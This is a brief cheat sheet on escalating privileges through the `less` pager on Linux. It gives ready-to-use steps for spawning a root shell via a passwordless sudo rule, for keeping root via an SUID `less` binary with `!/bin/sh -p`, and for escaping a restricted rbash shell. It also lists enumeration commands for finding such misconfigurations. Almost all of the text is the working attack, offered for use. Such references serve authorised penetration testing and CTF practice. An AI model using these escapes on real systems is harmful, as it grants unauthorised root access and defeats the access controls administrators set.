# Privilege Escalation: less

* **How it works:** The `less` command is used to view text files page by page, but typing `!` inside the viewer tells `less` to run any OS command directly.
* **When to use (Use Case):**
  * **Sudo Use Case:** When `sudo -l` shows `(ALL : ALL) NOPASSWD: /usr/bin/less` (admin allowed viewing log files as root).
  * **SUID Use Case:** When `linpeas.sh` or `find / -perm -4000 2>/dev/null` shows `less` has the SUID bit (`-rwsr-xr-x`) owned by root.
  * **Shell Escape Use Case:** When you are stuck in a restricted shell (`rbash`) or viewing output piped into `less` and want a normal shell.

---

### 1. Sudo Method (Gain Root via `sudo`)
* **Use Case:** You have `sudo` permission on `less` without a password.
Step 1: Open any existing file with sudo:
```bash
sudo less /etc/profile
```
Step 2: Type this inside `less` and press Enter:
```text
!/bin/sh
```

### 2. SUID Method (Gain Root via SUID Bit)
* **Use Case:** The `less` binary has SUID permission (`4755`) set by root. Note that `-p` is mandatory so the shell does not drop root privileges.
Step 1: Open any existing file:
```bash
./less /etc/profile
```
Step 2: Type this inside `less` and press Enter:
```text
!/bin/sh -p
```

### 3. Restricted Shell Escape (`rbash` Bypass)
* **Use Case:** You are trapped in a restricted shell and want to escape into a normal `/bin/sh` shell as your current user.
Step 1: Open any file:
```bash
less /etc/profile
```
Step 2: Type this inside `less` and press Enter:
```text
!/bin/sh
```
